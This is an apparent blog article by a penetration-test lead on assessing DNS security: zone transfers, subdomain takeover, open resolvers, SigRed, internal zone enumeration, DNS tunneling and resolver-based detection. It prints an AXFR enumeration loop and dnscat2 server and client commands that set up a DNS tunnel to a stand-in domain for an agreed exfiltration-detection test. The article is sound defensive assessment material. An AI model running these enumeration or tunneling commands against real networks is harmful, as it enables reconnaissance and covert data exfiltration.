# DNS Security Assessment: the map, the resolver, and the channel nobody decodes

Five thousand internal hostnames from a single forgotten zone transfer. That happened once, on a provider-run secondary, and it doubled the effective scope of the external assessment in one response. DNS is the only protocol that appears in every phase of every engagement: it is the reconnaissance input, the internal attack surface, the map of the estate, and a C2 and exfiltration channel that most SOC stacks still cannot see. My position is that organizations treat DNS as plumbing when it is actually their most complete inventory -- and the assessment is largely the process of proving that the inventory is readable, spoofable, and unmonitored by the people who own it. The public namespace tells you what the organization forgot; the resolvers tell you what an attacker can rewrite; the internal zone tells you where everything worth taking actually lives.

## The public namespace: what it gives away and what it owes

Start with the delegation map across every zone the client can be associated with -- the main domain, the acquisitions, the country-code domains marketing registered a decade ago -- and run AXFR against every authoritative nameserver. Zone transfer success is rarer than it used to be, but when it lands it is engagement-restructuring: internal naming conventions, undocumented hosts, VPN concentrator names:

```bash
for ns in $(dig +short NS targetcorp.com); do
  dig "@$ns" targetcorp.com AXFR +noall +answer | head -40
done
```

Then walk the namespace for dangling references: every CNAME pointing at a deprovisioned cloud service (`*.s3.amazonaws.com`, `*.cloudapp.azure.com`, `*.herokuapp.com`) is a potential subdomain takeover, and a takeover at a hostname referenced in OAuth redirect URIs, SPF records, or login pages converts an informational finding into an account-takeover or phishing primitive. Correlate the zone with certificate transparency logs -- certificates issued for hostnames the zone does not contain are shadow infrastructure, and shadow infrastructure is unpatched by definition. Read the zone one more way and it stops being a list: the public zone is a maintained artifact, and its maintenance quality is a proxy for the organization's infrastructure hygiene generally.

## Recursion, cache, and the amplifier question

Test every resolver for open recursion from the right vantage points -- resolver ACLs frequently distinguish source networks, and a resolver that refuses your VPS may answer happily from a customer range or the client's own guest Wi-Fi. An open resolver is both a reconnaissance vector (RDNS sweeps and cached-entry probing can enumerate internal names from outside) and an amplification liability for the wider internet. Cache poisoning assessment needs honesty about difficulty: the Kaminsky-era race is closed on modern resolvers with proper source-port randomization and 0x20-style hardening, but the operational cases persist -- resolvers accepting records for domains they should not, forwarders pinning stale or hijacked upstream answers, and the case that recurs at telco scale: recursive resolvers on the CPE fleet running firmware nobody has patched since provisioning, each one a small, unmonitored, attacker-writable cache at the network edge.

Known critical bugs give the assessment its teeth. CVE-2020-1350 (SigRed, the Windows DNS integer overflow reachable pre-auth for RCE on the domain controller) is the canonical proof that a resolver is not plumbing -- it is a service running as SYSTEM on every DC in the estate. Patch posture on DNS server software is a tier-one finding everywhere I test.

## The internal namespace is the map attackers steal

The internal DNS assessment is where the highest-value findings live, because internal zones are the estate's self-portrait: service hostnames reveal architecture, environment naming reveals the deployment model, and reverse zones make lateral movement efficient. Assess what an attacker with a workstation foothold can enumerate -- zone reads via the RPC and WMI interfaces on Windows DNS (`Get-DnsServerZone`-equivalent enumeration through the DNSServer service), AXFR against internal nameservers, reverse-zone walks -- and whether that enumeration requires any privilege at all. On most estates the answer is that a domain user can enumerate the DNS structure without special rights, which is by design in AD-integrated zones but rarely modeled as exposure. Then test integrity from the inside: can a workstation register or overwrite records (secure dynamic updates misconfigured to non-secure), and do the naming conventions in the zone match the segmentation claims the client made? I have restructured segmentation test plans purely from what an internal zone walk revealed about tier boundaries.

The comparison that makes this land for clients: segmentation reviews answer "what can a host reach"; internal DNS answers "what does the network believe exists." The difference between those two answers is where shadow systems and forgotten management interfaces live.

## Exfiltration and C2: the channel your sensors are not decoding

DNS tunneling is the exfiltration channel of last resort precisely because it is so durable: TXT and NULL record queries, encoded subdomain labels, and even plain A-record label abuse carry data out through infrastructure every network allows to the resolver. Test whether the SOC can detect it -- generate a controlled tunnel in an agreed window and ask whether any alert fires:

```bash
# controlled tunnel test, agreed window: does anything alert?
dnscat2-v0.07 --dns "domain=tunnel.corp.example,port=53"    # server side
./dnscat2-v0.07 tunnel.corp.example                          # client inside the estate
```

On most assessments the honest answer is silence. Flow tools see the volume anomaly eventually, content inspection sees nothing, and no policy exists to alert on high-entropy label patterns. Also assess the egress posture: are client resolvers forced (all UDP/53 and TCP/53 egress blocked except the designated resolvers), or can a compromised host query arbitrary nameservers directly, which is the configuration tunneling needs and the one I most commonly find on server segments. DoH changes the calculus again -- a browser can tunnel past the resolver entirely -- so the assessment should note where DoH is permitted and whether the resolver's visibility assumptions survive it. The framing I use in reports: DNS is the one protocol every host is allowed to speak to an untrusted destination, and an unforced resolver egress policy is an exfiltration grant with nobody's signature on it.

## Spoofable identities and the trust anchors nobody verifies

DNSSEC deployment on client domains is usually partial or absent, and the assessment question is not "is DNSSEC enabled" but "which of the client's identities can be spoofed from an on-path position." Registrable-adjacent domains -- the typos, the abandoned marketing domains, the third-party senders -- are spoofable trivially where no DNSSEC and no DMARC exist, and those spoofs feed phishing chains the email security review normally owns but the DNS assessment should hand over. Where DNSSEC is deployed, verify chain validity and rollover hygiene, because a broken DS record or a stale KSK is an availability finding, not a security one. My reporting discipline: separate the spoofable-identity findings (attack-relevant) from the best-practice gaps (advisory), because presenting DNSSEC absence as equivalent to an open resolver destroys the report's credibility with network engineers who know the difference.

## Detection surface: what the resolver can tell you if asked

The resolver is the defender's best sensor in this space, and the telemetry is nameable. What I build detections on: high-entropy QNAMEs and abnormal label-length distributions (tunneling signature -- alert on labels exceeding ~30 characters and per-client unique-subdomain rates); NXDOMAIN floods per client (tunnel tooling probing fake domains, and also miscreant scans); queries for internal hostnames arriving on external-facing resolvers (zone-enumeration attempts); zone transfer attempts against authoritative servers (AXFR attempts are never legitimate in production); and DNS server patch telemetry as a control check (SigRed-class CVEs confirmed remediated, Windows DNS and BIND versions inventoried). Wire-level identifiers that map cleanly: dnstap or PCAP-derived query logs keyed by client IP, query name, query type (TXT/NULL volume ratio), and response size distribution. The assessment table I hand over:

| Signal | Observable | Meaning | Noise |
|---|---|---|---|
| high-entropy labels, TXT-heavy | dnstap qname stream | tunneling in progress | low |
| AXFR attempt | authoritative server logs | enumeration | none |
| NXDOMAIN burst per client | resolver counters | tunnel probe or malware DGA | medium |
| internal name queried externally | external resolver logs | recon via cached-entry probing | low |
| DoH endpoints from servers | egress logs | visibility bypass | medium |
| resolver version drift | patch inventory | SigRed-class exposure | none |

One finding from two separate telco estates shapes how I report this whole area: the open-recursion problem was not on the client's resolvers at all -- it was on the CPE fleet they had shipped to customers years earlier, making the client an amplifier for third-party attacks at a scale their own DDoS story never accounted for. DNS exposure does not respect your asset boundary; assess everything you operate, including the things you shipped to other people.

Your DNS namespace is the most accurate map of your organization anyone has ever drawn. The only question is who gets to read it.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
